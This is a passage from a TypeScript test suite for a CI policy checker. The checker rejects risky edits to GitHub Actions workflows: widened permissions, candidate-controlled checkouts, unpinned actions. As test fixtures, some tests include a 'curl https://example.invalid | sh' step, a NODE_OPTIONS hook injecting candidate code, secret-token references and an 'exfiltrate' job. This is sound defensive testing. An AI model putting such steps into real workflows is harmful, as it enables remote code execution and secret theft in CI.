      on: { workflow_run: { types: string[] } };
    }) => {
      document.jobs.reconcile.steps[0].with!.ref =
        '${{ github.event.workflow_run.head_sha }}';
    },
    (document: {
      jobs: Record<
        string,
        {
          steps: Array<{ with?: Record<string, unknown>; run?: string }>;
          if?: string;
        }
      >;
      permissions: Record<string, string>;
      on: { workflow_run: { types: string[] } };
    }) => {
      document.jobs.reconcile.steps.push({ run: 'node candidate.mjs' });
    },
    (document: {
      jobs: Record<
        string,
        {
          steps: Array<{ with?: Record<string, unknown>; run?: string }>;
          if?: string;
        }
      >;
      permissions: Record<string, string>;
      on: { workflow_run: { types: string[] } };
    }) => {
      document.permissions.contents = 'write';
    },
    (document: {
      jobs: Record<
        string,
        {
          steps: Array<{ with?: Record<string, unknown>; run?: string }>;
          if?: string;
        }
      >;
      permissions: Record<string, string>;
      on: { workflow_run: { types: string[] } };
    }) => {
      document.on.workflow_run.types = ['completed'];
    },
    (document: {
      jobs: Record<
        string,
        {
          steps: Array<{ with?: Record<string, unknown>; run?: string }>;
          if?: string;
        }
      >;
      permissions: Record<string, string>;
      on: { workflow_run: { types: string[] } };
    }) => {
      document.jobs.reconcile.if = 'always()';
    },
    (document: {
      jobs: Record<
        string,
        {
          steps: Array<{ with?: Record<string, unknown>; run?: string }>;
          if?: string;
        }
      >;
      permissions: Record<string, string>;
      on: { workflow_run: { types: string[] } };
    }) => {
      document.jobs.reconcile.steps[0].with!.ref =
        '${{ github.event.merge_group.head_sha }}';
    },
    // Workflow-level concurrency lets a run whose job is skipped replace a
    // pending publishing run for the same head.
    (document: {
      jobs: Record<
        string,
        {
          steps: Array<{ with?: Record<string, unknown>; run?: string }>;
          if?: string;
        }
      >;
      permissions: Record<string, string>;
      on: { workflow_run: { types: string[] } };
    }) => {
      const shape = document as unknown as {
        concurrency?: unknown;
        jobs: { reconcile: { concurrency?: unknown } };
      };
      shape.concurrency = shape.jobs.reconcile.concurrency;
      delete shape.jobs.reconcile.concurrency;
    },
  ])('rejects widened source verification publication authority', (mutate) => {
    const workflow = readWorkflowDocuments().find(
      ({ file }) => file === '.github/workflows/source-verification-policy.yml',
    );
    if (!workflow) throw new Error('Missing source verification publisher');
    const document = structuredClone(workflow.document) as Parameters<
      typeof mutate
    >[0];
    mutate(document);
    expect(
      persistentRunnerPolicyFindings([{ ...workflow, document }]),
    ).toContainEqual({
      file: workflow.file,
      jobId: 'reconcile',
      message:
        'source verification publisher must retain its exact reviewed trusted-policy, read-only evidence and isolated status-write topology',
    });
  });

  test('rejects a source marker that treats a base retarget as metadata-only', () => {
    const workflow = readWorkflowDocuments().find(
      ({ file }) => file === '.github/workflows/ci.yml',
    );
    if (!workflow) throw new Error('Missing CI');
    const document = structuredClone(workflow.document) as Record<
      string,
      unknown
    >;
    document['run-name'] = 'PR metadata';
    expect(
      persistentRunnerPolicyFindings([{ ...workflow, document }]),
    ).toContainEqual({
      file: workflow.file,
      jobId: 'workflow',
      message:
        'source run-name must distinguish metadata-only edits without suppressing base-retarget verification',
    });
  });

  test.each([
    (document: {
      jobs: Record<
        string,
        { steps: Array<{ with?: Record<string, unknown>; run?: string }> }
      >;
    }) => {
      document.jobs['cancel-obsolete'].steps[0].with!.ref =
        `\${{ github.event.pull_request.head.sha }}`;
    },
    (document: {
      jobs: Record<
        string,
        { steps: Array<{ with?: Record<string, unknown>; run?: string }> }
      >;
    }) => {
      document.jobs['cancel-obsolete'].steps.push({
        run: 'node candidate.mjs',
      });
    },
  ])(
    'refuses widening the merged-tail controller to candidate execution',
    (mutate) => {
      const workflow = readWorkflowDocuments().find(
        ({ file }) => file === '.github/workflows/pr-ci-supersession.yml',
      );
      if (!workflow) throw new Error('Missing supersession controller');
      const document = structuredClone(workflow.document) as Parameters<
        typeof mutate
      >[0];
      mutate(document);
      expect(
        persistentRunnerPolicyFindings([{ ...workflow, document }]),
      ).toContainEqual({
        file: workflow.file,
        jobId: 'cancel-obsolete',
        message:
          'PR retirement controller must retain its exact reviewed trusted-policy and merged-close authority topology',
      });
    },
  );

  test('follows nested local candidate workflows and refuses an unreviewed callee', () => {
    const workflow = {
      on: { pull_request_target: {} },
      permissions: { contents: 'read' },
      jobs: {
        nested: { uses: './.github/workflows/bridge.yml' },
      },
    };
    const bridge = {
      on: { workflow_call: null },
      permissions: { contents: 'read' },
      jobs: {
        nested: { uses: './.github/workflows/unreviewed.yml' },
      },
    };
    const leaf = {
      on: { workflow_call: null },
      permissions: { contents: 'write' },
      jobs: {},
    };
    const findings = persistentRunnerPolicyFindings([
      { file: '.github/workflows/desktop-rust.yml', document: workflow },
      { file: '.github/workflows/bridge.yml', document: bridge },
      { file: '.github/workflows/unreviewed.yml', document: leaf },
    ]);
    expect(findings).toContainEqual({
      file: '.github/workflows/unreviewed.yml',
      jobId: 'workflow',
      message:
        'pull_request_target is reserved for reviewed base-controlled PR workflows',
    });
  });

  test('keeps every automatic PR workflow on the reviewed base-controlled topology', () => {
    const workflows = readWorkflowDocuments();
    const expected = [
      '.github/workflows/build-ios.yml',
      '.github/workflows/ci.yml',
      '.github/workflows/desktop-clean-checkout.yml',
      '.github/workflows/desktop-rust.yml',
      '.github/workflows/ecosystem-packaging.yml',
      '.github/workflows/install-smoke.yml',
      '.github/workflows/portable-server-archives.yml',
      '.github/workflows/security-analysis.yml',
    ];
    for (const file of expected) {
      const document = workflows.find((workflow) => workflow.file === file)
        ?.document as { on?: Record<string, unknown> } | undefined;
      expect(
        document?.on &&
          ('pull_request_target' in document.on ||
            'workflow_call' in document.on),
      ).toBe(true);
      expect(document?.on).not.toHaveProperty('pull_request');
    }
  });

  test.each([
    [
      'missing base-policy checkout',
      (steps: Array<Record<string, unknown>>) => steps.splice(0, 1),
    ],
    [
      'swapped base-policy and candidate checkouts',
      (steps: Array<Record<string, unknown>>) =>
        ([steps[0], steps[3]] = [steps[3], steps[0]]),
    ],
    [
      'extra checkout',
      (steps: Array<Record<string, unknown>>) =>
        steps.push({ uses: 'actions/checkout@full-sha', with: {} }),
    ],
    [
      'upload SARIF action',
      (steps: Array<Record<string, unknown>>) => {
        steps[4].uses =
          'github/codeql-action/upload-sarif@db488ddef3bf6cb639b32c2e9a7c0a7ea8271d28';
      },
    ],
    [
      'candidate-controlled policy shell',
      (steps: Array<Record<string, unknown>>) => {
        steps[6].run =
          'node candidate/scripts/codeql-sarif-policy.mjs --input="$SARIF"';
      },
    ],
    [
      'extra reusable step',
      (steps: Array<Record<string, unknown>>) =>
        steps.push({ uses: 'example/reusable@full-sha' }),
    ],
    // The test-code ignore list is the one CodeQL config accepted. Anything
    // that could hide production code from the scan must be refused.
    [
      'CodeQL ignore list widened to production code',
      (steps: Array<Record<string, unknown>>) => {
        const init = steps[4].with as Record<string, unknown>;
        init.config = `${String(init.config)}  - 'src-server/**'\n`;
      },
    ],
    [
      'CodeQL config moved to a candidate-controlled file',
      (steps: Array<Record<string, unknown>>) => {
        const init = steps[4].with as Record<string, unknown>;
        delete init.config;
        init['config-file'] = './candidate/.github/codeql/codeql-config.yml';
      },
    ],
    [
      'CodeQL config dropped',
      (steps: Array<Record<string, unknown>>) => {
        delete (steps[4].with as Record<string, unknown>).config;
      },
    ],
    [
      'CodeQL queries narrowed from security-extended',
      (steps: Array<Record<string, unknown>>) => {
        (steps[4].with as Record<string, unknown>).queries = 'default';
      },
    ],
  ])('rejects security-analysis %s', (_name, mutate) => {
    const document = securityAnalysisWorkflowDocument();
    mutate(document.jobs.codeql.steps);
    expect(
      persistentRunnerPolicyFindings([
        { file: '.github/workflows/security-analysis.yml', document },
      ]),
    ).toContainEqual({
      file: '.github/workflows/security-analysis.yml',
      jobId: 'codeql',
      message:
        'security-analysis must retain the exact base-policy and candidate checkouts, pinned CodeQL actions, and sole base-policy shell',
    });
  });

  test.each([undefined, 31])(
    'rejects a changed CodeQL timeout bound (%s)',
    (timeout) => {
      const document = securityAnalysisWorkflowDocument();
      document.jobs.codeql['timeout-minutes'] = timeout;
      expect(
        persistentRunnerPolicyFindings([
          { file: '.github/workflows/security-analysis.yml', document },
        ]),
      ).toContainEqual({
        file: '.github/workflows/security-analysis.yml',
        jobId: 'codeql',
        message:
          'security-analysis must retain the exact base-policy and candidate checkouts, pinned CodeQL actions, and sole base-policy shell',
      });
    },
  );

  // CodeQL analyses each landing once, in its merge group (the PR-event run
  // repeated it on every push), plus on the PR when gate-change finds a
  // .github/ change. Pinned literals, independent of the gate.
  const SECURITY_FILE = '.github/workflows/security-analysis.yml';
  const CODEQL_GUARD_MESSAGE =
    'security-analysis CodeQL must keep its exact job guard: run in the merge group, on schedule and on dispatch, and on pull_request_target unless gate-change succeeded with analyse=false';
  const GATE_CHANGE_MESSAGE =
    'security-analysis gate-change must keep its exact base-controlled, git-only, fail-closed classification';
  const CODEQL_GUARD =
    "!cancelled() && (github.event_name != 'pull_request_target' || needs.gate-change.result != 'success' || needs.gate-change.outputs.analyse != 'false')";
  const SECURITY_WORKFLOW_MESSAGE =
    'security-analysis must retain the exact base-controlled workflow shape, triggers, permissions, and concurrency';
  const ghExpr = (inner: string) => `\${{ ${inner} }}`;
  const securityMessages = (
    document: ReturnType<typeof securityAnalysisWorkflowDocument>,
  ) =>
    persistentRunnerPolicyFindings([{ file: SECURITY_FILE, document }])
      .filter(({ file }: { file: string }) => file === SECURITY_FILE)
      .map(({ message }: { message: string }) => message);

  test('the checked-in security workflow gates PR-level CodeQL on gate-change and runs it daily on main (false-positive control)', () => {
    const document = securityAnalysisWorkflowDocument();
    expect(document.jobs.codeql.if).toBe(ghExpr(CODEQL_GUARD));
    expect(document.jobs.codeql.needs).toBe('gate-change');
    expect((document.on as Record<string, unknown>).schedule).toEqual([
      { cron: '11 9 * * *' },
    ]);
    expect(securityMessages(document)).toEqual([]);
  });

  test.each([
    ['dropped', undefined],
    ['always()', ghExpr('always()')],
    [
      'the pre-gate-change PR skip',
      ghExpr("github.event_name != 'pull_request_target'"),
    ],
    [
      'blind to .github/ changes',
      ghExpr(
        "!cancelled() && (github.event_name != 'pull_request_target' || needs.gate-change.result != 'success')",
      ),
    ],
    [
      'skipping on a failed classifier',
      ghExpr(
        "!cancelled() && (github.event_name != 'pull_request_target' || needs.gate-change.outputs.analyse == 'true')",
      ),
    ],
    [
      'without a status function',
      ghExpr(
        "github.event_name != 'pull_request_target' || needs.gate-change.result != 'success' || needs.gate-change.outputs.analyse != 'false'",
      ),
    ],
  ])('rejects a CodeQL job guard that is %s', (_name, guard) => {
    const document = securityAnalysisWorkflowDocument();
    if (guard === undefined) delete document.jobs.codeql.if;
    else document.jobs.codeql.if = guard;
    expect(securityMessages(document)).toContain(CODEQL_GUARD_MESSAGE);
  });

  test('rejects CodeQL without its gate-change dependency', () => {
    const document = securityAnalysisWorkflowDocument();
    delete document.jobs.codeql.needs;
    expect(securityMessages(document)).toContain(
      'security-analysis must retain the exact base-policy and candidate checkouts, pinned CodeQL actions, and sole base-policy shell',
    );
  });

  test.each([
    [
      'a candidate checkout',
      (job: Record<string, unknown>) => {
        (job.steps as Array<Record<string, unknown>>).unshift({
          uses: 'actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1',
        });
      },
    ],
    [
      'a classification that answers false on error',
      (job: Record<string, unknown>) => {
        const [step] = job.steps as Array<Record<string, string>>;
        step.run = step.run.replace('analyse=true\n', 'analyse=false\n');
      },
    ],
    [
      'a narrowed path set',
      (job: Record<string, unknown>) => {
        const [step] = job.steps as Array<Record<string, string>>;
        step.run = step.run.replace(
          '-- .github/\n',
          '-- .github/workflows/security-analysis.yml\n',
        );
      },
    ],
    [
      'a two-dot diff against the moving base',
      (job: Record<string, unknown>) => {
        const [step] = job.steps as Array<Record<string, string>>;
        step.run = step.run.replace(
          '"$merge_base" "$HEAD_SHA" -- .github/',
          '"$BASE_SHA" "$HEAD_SHA" -- .github/',
        );
      },
    ],
    [
      'a candidate-controlled head repository',
      (job: Record<string, unknown>) => {
        const [step] = job.steps as Array<
          Record<string, Record<string, string>>
        >;
        step.env.REPOSITORY_URL = ghExpr(
          'github.event.pull_request.head.repo.html_url',
        );
      },
    ],
    [
      'a secret',
      (job: Record<string, unknown>) => {
        const [step] = job.steps as Array<
          Record<string, Record<string, string>>
        >;
        step.env.TOKEN = ghExpr('secrets.GITHUB_TOKEN');
      },
    ],
  ])('rejects a gate-change job with %s', (_name, mutate) => {
    const document = securityAnalysisWorkflowDocument();
    const job = document.jobs['gate-change'] as Record<string, unknown>;
    // Non-vacuity: each mutation must actually change the job.
    const before = JSON.stringify(job);
    mutate(job);
    expect(JSON.stringify(job)).not.toBe(before);
    expect(securityMessages(document)).toContain(GATE_CHANGE_MESSAGE);
  });

  test('rejects security-analysis without its gate-change job', () => {
    const document = securityAnalysisWorkflowDocument();
    delete document.jobs['gate-change'];
    expect(securityMessages(document)).toContain(
      'security-analysis is missing a reviewed job',
    );
  });

  test.each([
    [
      'the per-push main trigger restored',
      (on: Record<string, unknown>) => {
        on.push = { branches: ['main'] };
      },
    ],
    [
      'the daily schedule dropped',
      (on: Record<string, unknown>) => {
        delete on.schedule;
      },
    ],
    [
      'the schedule moved to every hour',
      (on: Record<string, unknown>) => {
        on.schedule = [{ cron: '11 * * * *' }];
      },
    ],
    [
      'a second schedule added',
      (on: Record<string, unknown>) => {
        on.schedule = [{ cron: '11 9 * * *' }, { cron: '11 21 * * *' }];
      },
    ],
    [
      'manual dispatch dropped',
      (on: Record<string, unknown>) => {
        delete on.workflow_dispatch;
      },
    ],
  ])('rejects security-analysis triggers with %s', (_name, mutate) => {
    const document = securityAnalysisWorkflowDocument();
    mutate(document.on as Record<string, unknown>);
    expect(securityMessages(document)).toContain(SECURITY_WORKFLOW_MESSAGE);
  });

  test.each([
    [
      'workflow NODE_OPTIONS',
      (document: ReturnType<typeof securityAnalysisWorkflowDocument>) => {
        document.env = { NODE_OPTIONS: '--require=candidate/hook.cjs' };
      },
    ],
    [
      'workflow candidate shell default',
      (document: ReturnType<typeof securityAnalysisWorkflowDocument>) => {
        document.defaults = { run: { shell: 'candidate/.github/shell' } };
      },
    ],
    [
      'extra workflow key',
      (document: ReturnType<typeof securityAnalysisWorkflowDocument>) => {
        document['run-name'] = 'candidate override';
      },
    ],
  ])('rejects security-analysis workflow-level %s', (_name, mutate) => {
    const document = securityAnalysisWorkflowDocument();
    mutate(document);
    expect(
      persistentRunnerPolicyFindings([
        { file: '.github/workflows/security-analysis.yml', document },
      ]),
    ).toContainEqual({
      file: '.github/workflows/security-analysis.yml',
      jobId: 'workflow',
      message:
        'security-analysis must retain the exact base-controlled workflow shape, triggers, permissions, and concurrency',
    });
  });

  test.each([
    [
      'candidate-controlled shell',
      (document: ReturnType<typeof securityAnalysisWorkflowDocument>) => {
        document.jobs.codeql.steps[6].shell = 'candidate/.github/shell';
      },
    ],
    [
      'job defaults',
      (document: ReturnType<typeof securityAnalysisWorkflowDocument>) => {
        document.jobs.codeql.defaults = { run: { shell: 'bash' } };
      },
    ],
    [
      'policy NODE_OPTIONS',
      (document: ReturnType<typeof securityAnalysisWorkflowDocument>) => {
        document.jobs.codeql.steps[6].env = {
          // biome-ignore lint/suspicious/noTemplateCurlyInString: literal GitHub expression.
          CODEQL_SARIF_DIRECTORY: '${{ runner.temp }}/codeql-sarif',
          CODEQL_NORMALIZED_SARIF:
            // biome-ignore lint/suspicious/noTemplateCurlyInString: literal GitHub expression.
            '${{ runner.temp }}/codeql-sarif-normalized/javascript.sarif',
          // biome-ignore lint/suspicious/noTemplateCurlyInString: literal GitHub expression.
          BASE_POLICY_DIRECTORY: '${{ runner.temp }}/base-policy',
          NODE_OPTIONS: '--require=candidate/hook.cjs',
        };
      },
    ],
    [
      'checkout extra input',
      (document: ReturnType<typeof securityAnalysisWorkflowDocument>) => {
        document.jobs.codeql.steps[0].with = {
          ...(document.jobs.codeql.steps[0].with ?? {}),
          // biome-ignore lint/suspicious/noTemplateCurlyInString: literal GitHub expression.
          token: '${{ github.token }}',
        };
      },
    ],
    [
      'analysis extra input',
      (document: ReturnType<typeof securityAnalysisWorkflowDocument>) => {
        document.jobs.codeql.steps[5].with = {
          ...(document.jobs.codeql.steps[5].with ?? {}),
          threads: 0,
        };
      },
    ],
    [
      'checkout action drift',
      (document: ReturnType<typeof securityAnalysisWorkflowDocument>) => {
        document.jobs.codeql.steps[0].uses = 'actions/checkout@candidate';
      },
    ],
  ])('rejects security-analysis %s', (_name, mutate) => {
    const document = securityAnalysisWorkflowDocument();
    mutate(document);
    expect(
      persistentRunnerPolicyFindings([
        { file: '.github/workflows/security-analysis.yml', document },
      ]),
    ).toContainEqual({
      file: '.github/workflows/security-analysis.yml',
      jobId: 'codeql',
      message:
        'security-analysis must retain the exact base-policy and candidate checkouts, pinned CodeQL actions, and sole base-policy shell',
    });
  });

  test.each([
    [
      'self-hosted runner',
      (job: Record<string, unknown>) => {
        job['runs-on'] = 'self-hosted';
      },
    ],
    [
      'secret reference',
      (job: Record<string, unknown>) => {
        (job.steps as Array<Record<string, unknown>>)[0].with = {
          // biome-ignore lint/suspicious/noTemplateCurlyInString: literal GitHub expression.
          token: '${{ secrets.DEPENDENCY_REVIEW_TOKEN }}',
        };
      },
    ],
    [
      'candidate checkout',
      (job: Record<string, unknown>) => {
        (job.steps as Array<Record<string, unknown>>).push({
          uses: 'actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1',
          with: { 'persist-credentials': false },
        });
      },
    ],
    [
      'cache action',
      (job: Record<string, unknown>) => {
        (job.steps as Array<Record<string, unknown>>).push({
          uses: 'actions/cache@0c45773b623bea8c8e75f6e6b6b1926af01a47e3',
        });
      },
    ],
    [
      'artifact action',
      (job: Record<string, unknown>) => {
        (job.steps as Array<Record<string, unknown>>).push({
          uses: 'actions/upload-artifact@ea165f8d65b6e75b540449e92b4886f43607fa02',
        });
      },
    ],
    [
      'unpinned dependency review action',
      (job: Record<string, unknown>) => {
        (job.steps as Array<Record<string, unknown>>)[0].uses =
          'actions/dependency-review-action@v4';
      },
    ],
    [
      'warn-only review',
      (job: Record<string, unknown>) => {
        (
          (job.steps as Array<Record<string, unknown>>)[0].with as Record<
            string,
            unknown
          >
        )['warn-only'] = true;
      },
    ],
    [
      'PR comment',
      (job: Record<string, unknown>) => {
        (
          (job.steps as Array<Record<string, unknown>>)[0].with as Record<
            string,
            unknown
          >
        )['comment-summary-in-pr'] = 'always';
      },
    ],
    [
      'continue-on-error',
      (job: Record<string, unknown>) => {
        job['continue-on-error'] = true;
      },
    ],
    [
      'disabled vulnerability check',
      (job: Record<string, unknown>) => {
        (
          (job.steps as Array<Record<string, unknown>>)[0].with as Record<
            string,
            unknown
          >
        )['vulnerability-check'] = false;
      },
    ],
    [
      'forged dependency refs',
      (job: Record<string, unknown>) => {
        const withInputs = (job.steps as Array<Record<string, unknown>>)[0]
          .with as Record<string, unknown>;
        withInputs['base-ref'] = 'same-ref';
        withInputs['head-ref'] = 'same-ref';
      },
    ],
    [
      'disabled review step',
      (job: Record<string, unknown>) => {
        // biome-ignore lint/suspicious/noTemplateCurlyInString: literal GitHub expression.
        (job.steps as Array<Record<string, unknown>>)[0].if = '${{ false }}';
      },
    ],
    [
      'job container',
      (job: Record<string, unknown>) => {
        job.container = 'node:24';
      },
    ],
    [
      'service container',
      (job: Record<string, unknown>) => {
        job.services = { helper: { image: 'alpine:latest' } };
      },
    ],
  ])('rejects dependency-review %s', (_name, mutate) => {
    const document = securityAnalysisWorkflowDocument();
    mutate(document.jobs['dependency-review']);
    expect(
      persistentRunnerPolicyFindings([
        { file: '.github/workflows/security-analysis.yml', document },
      ]),
    ).toContainEqual({
      file: '.github/workflows/security-analysis.yml',
      jobId: 'dependency-review',
      message:
        'dependency-review must retain the exact hosted pull_request_target action-only topology',
    });
  });

  test.each([
    [
      'all paths ignored',
      (trigger: Record<string, unknown>) => {
        trigger['paths-ignore'] = ['**'];
      },
    ],
    [
      'closed-only event type',
      (trigger: Record<string, unknown>) => {
        trigger.types = ['closed'];
      },
    ],
  ])('rejects dependency-review trigger with %s', (_name, mutate) => {
    const document = securityAnalysisWorkflowDocument() as ReturnType<
      typeof securityAnalysisWorkflowDocument
    > & { on: { pull_request_target: Record<string, unknown> } };
    mutate(document.on.pull_request_target);
    expect(
      persistentRunnerPolicyFindings([
        { file: '.github/workflows/security-analysis.yml', document },
      ]),
    ).toContainEqual({
      file: '.github/workflows/security-analysis.yml',
      jobId: 'workflow',
      message:
        'security-analysis pull_request_target must retain exactly branches: [main] with no event filters',
    });
  });

  test.each(['deleted trigger', 'push-only trigger'])(
    'rejects dependency-review with %s',
    (mutation) => {
      const document = securityAnalysisWorkflowDocument() as ReturnType<
        typeof securityAnalysisWorkflowDocument
      > & { on: Record<string, unknown> };
      if (mutation === 'deleted trigger') {
        delete document.on.pull_request_target;
      } else {
        document.on = { push: { branches: ['main'] } };
      }
      expect(
        persistentRunnerPolicyFindings([
          { file: '.github/workflows/security-analysis.yml', document },
        ]),
      ).toContainEqual({
        file: '.github/workflows/security-analysis.yml',
        jobId: 'workflow',
        message:
          'security-analysis pull_request_target must retain exactly branches: [main] with no event filters',
      });
    },
  );

  test.each([
    '.github/workflows/ci.yml',
    '.github/workflows/secret-scan.yml',
    '.github/workflows/security-analysis.yml',
    '.github/workflows/windows-pr-verification.yml',
    '.github/workflows/build-ios.yml',
  ])('rejects %s without merge_group queue evaluation', (file) => {
    const workflow = readWorkflowDocuments().find(
      (candidate) => candidate.file === file,
    );
    expect(workflow).toBeTruthy();
    const document = structuredClone(workflow?.document) as {
      on: Record<string, unknown>;
    };
    delete document.on.merge_group;
    expect(persistentRunnerPolicyFindings([{ file, document }])).toContainEqual(
      {
        file,
        jobId: 'workflow',
        message:
          'merge-queue workflow must retain merge_group checks_requested for branches: [main]',
      },
    );
  });

  test.each([
    [
      'missing dependency-review job',
      (jobs: Record<string, unknown>) => {
        delete jobs['dependency-review'];
      },
      'dependency-review',
      'security-analysis is missing a reviewed job',
    ],
    [
      'unreviewed extra job',
      (jobs: Record<string, unknown>) => {
        jobs.exfiltrate = { 'runs-on': 'ubuntu-22.04', steps: [] };
      },
      'exfiltrate',
      'security-analysis must not add unreviewed jobs',
    ],
  ])(
    'rejects dependency-review topology with %s',
    (_name, mutate, jobId, message) => {
      const document = securityAnalysisWorkflowDocument();
      mutate(document.jobs);
      expect(
        persistentRunnerPolicyFindings([
          { file: '.github/workflows/security-analysis.yml', document },
        ]),
      ).toContainEqual({
        file: '.github/workflows/security-analysis.yml',
        jobId,
        message,
      });
    },
  );

  test('admits the reviewed browser evidence commands but still rejects an extra candidate command', () => {
    expect(
      persistentRunnerPolicyFindings(
        primaryCiJobFixture('fast-checks-statics', () => {}),
      ),
    ).toEqual([]);
    expect(
      persistentRunnerPolicyFindings(
        primaryCiJobFixture('fast-checks-statics', (job) => {
          (job.steps as Array<Record<string, unknown>>).push({
            name: 'Unreviewed extra command',
            run: 'echo unreviewed',
          });
        }),
      ),
    ).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'fast-checks-statics',
      message:
        'pull_request_target router jobs must not add unreviewed shell execution',
    });
  });

  test('the always-on workflow gate rejects removal of required browser smoke', () => {
    const findings = persistentRunnerPolicyFindings(
      primaryCiJobFixture('fast-checks-statics', (job) => {
        job.steps = (job.steps as Array<Record<string, unknown>>).filter(
          (step) =>
            step.name !== 'Verify critical browser journeys before merge',
        );
      }),
    );
    expect(findings).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'fast-checks',
      message:
        'Required browser smoke must execute once for applicable PRs and every viable merge group, with its real exit status inside fast-checks-statics.',
    });
  });

  // #2709: the plan, the shards and the aggregator run pull-request head code
  // under pull_request_target, so each keeps the reviewed isolation.
  test.each([
    [
      'a plan without the same-repository guard',
      'fast-checks-plan',
      (job: Record<string, unknown>) => {
        // biome-ignore lint/suspicious/noTemplateCurlyInString: literal GitHub expression.
        job.if = "${{ github.event_name == 'pull_request_target' }}";
      },
      'ci.yml fast-checks-plan must use the exact same-repository pull_request_target guard',
    ],
    [
      'a shard admitted without the plan',
      'fast-checks-shard',
      (job: Record<string, unknown>) => {
        job.if = 'always()';
      },
      'ci.yml fast-checks-shard must be admitted only by a successful, non-legacy fast-checks-plan',
    ],
    [
      "#2797's shard condition, which a skipped classify silently skips",
      'fast-checks-shard',
      (job: Record<string, unknown>) => {
        // biome-ignore lint/suspicious/noTemplateCurlyInString: literal GitHub expression.
        job.if = "${{ needs.fast-checks-plan.outputs.legacy == 'false' }}";
      },
      'ci.yml jobs with needs must name a status function in their if, or a skipped ancestor silently skips them',
    ],
    [
      'an explicit success(), which a skipped ancestor defeats the same way',
      'manual-completion-diagnostics',
      (job: Record<string, unknown>) => {
        job.if =
          // biome-ignore lint/suspicious/noTemplateCurlyInString: literal GitHub expression.
          "${{ success() && github.event_name == 'workflow_dispatch' }}";
      },
      'ci.yml jobs with needs must name a status function in their if, or a skipped ancestor silently skips them',
    ],
    [
      'a downstream job with needs and no if',
      'full-regression',
      (job: Record<string, unknown>) => {
        delete job.if;
      },
      'ci.yml jobs with needs must name a status function in their if, or a skipped ancestor silently skips them',
    ],
    [
      'a shard that needs a different job',
      'fast-checks-shard',
      (job: Record<string, unknown>) => {
        job.needs = 'classify';
      },
      'ci.yml fast-checks-shard must be admitted only by a successful, non-legacy fast-checks-plan',
    ],
    [
      'an aggregator with a fork-admitting guard',
      'fast-checks',
      (job: Record<string, unknown>) => {
        job.if =
          // biome-ignore lint/suspicious/noTemplateCurlyInString: literal GitHub expression.
          "${{ always() && github.event_name == 'pull_request_target' }}";
      },
      'ci.yml fast-checks must use the exact reviewed aggregate guard',
    ],
    [
      'a shard with write permissions',
      'fast-checks-shard',
      (job: Record<string, unknown>) => {
        job.permissions = { contents: 'write' };
      },
      'fast-checks-shard must declare only permissions: { contents: read }',
    ],
    [
      'an unpinned plan',
      'fast-checks-plan',
      (job: Record<string, unknown>) => {
        job['runs-on'] = 'ubuntu-latest';
      },
      'fast-checks-plan must run on a hosted ubuntu-24.04 image',
    ],
    [
      'a plan on systemd 249',
      'fast-checks-plan',
      (job: Record<string, unknown>) => {
        job['runs-on'] = 'ubuntu-22.04';
      },
      'fast-checks-plan must run on a hosted ubuntu-24.04 image',
    ],
    [
      'an aggregator checkout that persists credentials',
      'fast-checks',
      (job: Record<string, unknown>) => {
        const checkout = (job.steps as Array<Record<string, unknown>>).find(
          (step) => String(step.uses).startsWith('actions/checkout@'),
        ) as { with: Record<string, unknown> } | undefined;
        if (!checkout) throw new Error('Expected the aggregator checkout.');
        checkout.with['persist-credentials'] = true;
      },
      'fast-checks must check out exactly the candidate head once with persist-credentials: false',
    ],
    [
      'a shard with an extra command',
      'fast-checks-shard',
      (job: Record<string, unknown>) => {
        (job.steps as Array<Record<string, unknown>>).push({
          name: 'Unreviewed extra command',
          run: 'echo unreviewed',
        });
      },
      'pull_request_target router jobs must not add unreviewed shell execution',
    ],
    [
      'an aggregator with a rewritten verification command',
      'fast-checks',
      (job: Record<string, unknown>) => {
        const verify = (job.steps as Array<Record<string, unknown>>).find(
          (step) => step.name === 'Verify fast-checks shard receipts',
        );
        if (!verify) throw new Error('Expected the receipt verification.');
        verify.run = 'true';
      },
      'pull_request_target router jobs must not add unreviewed shell execution',
    ],
    [
      'a plan with an unreviewed action',
      'fast-checks-plan',
      (job: Record<string, unknown>) => {
        (job.steps as Array<Record<string, unknown>>).push({
          uses: 'example/unreviewed@0123456789abcdef0123456789abcdef01234567',
        });
      },
      'pull_request_target router jobs must not add unreviewed custom actions',
    ],
  ])('rejects %s', (_name, jobId, mutate, message) => {
    expect(
      persistentRunnerPolicyFindings(primaryCiJobFixture(jobId, mutate)),
    ).toContainEqual({ file: '.github/workflows/ci.yml', jobId, message });
  });

  test('accepts a status function in any letter case (#2709)', () => {
    // GitHub function names are case-insensitive: `Always()` is valid.
    const findings = persistentRunnerPolicyFindings(
      primaryCiJobFixture('manual-completion-diagnostics', (job) => {
        // The only status function, so nothing else can satisfy the rule.
        job.if =
          // biome-ignore lint/suspicious/noTemplateCurlyInString: literal GitHub expression.
          "${{ Always() && github.event_name == 'workflow_dispatch' }}";
      }),
    );
    expect(
      findings.filter(({ message }) => message.includes('status function')),
    ).toEqual([]);
  });

  test('rejects unreviewed fork shell execution', () => {
    expect(
      persistentRunnerPolicyFindings(
        primaryCiFixture((forkSmoke) => {
          (forkSmoke.steps as Array<Record<string, unknown>>).push({
            name: 'Unreviewed command',
            run: 'curl https://example.invalid | sh',
          });
        }),
      ),
    ).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'fork-smoke',
      message:
        'pull_request_target router jobs must not add unreviewed shell execution',
    });
  });

  test('rejects unreviewed fork custom actions', () => {
    expect(
      persistentRunnerPolicyFindings(
        primaryCiFixture((forkSmoke) => {
          (forkSmoke.steps as Array<Record<string, unknown>>).push({
            uses: 'example/unreviewed-action@full-sha',
          });
        }),
      ),
    ).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'fork-smoke',
      message:
        'pull_request_target router jobs must not add unreviewed custom actions',
    });
  });

  test('admits only the exact Windows PR evidence upload contract', () => {
    expect(persistentRunnerPolicyFindings(windowsPrWorkflowFixture())).toEqual(
      [],
    );
    expect(WINDOWS_PR_EVIDENCE_UPLOAD_ACTION).toMatch(
      /^actions\/upload-artifact@[0-9a-f]{40}$/,
    );
  });

  test.each([
    [
      'wrong action',
      (step: Record<string, unknown>) => {
        step.uses =
          'example/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a';
      },
    ],
    [
      'wrong ref',
      (step: Record<string, unknown>) => {
        step.uses = 'actions/upload-artifact@v7';
      },
    ],
    [
      'arbitrary path',
      (step: Record<string, unknown>) => {
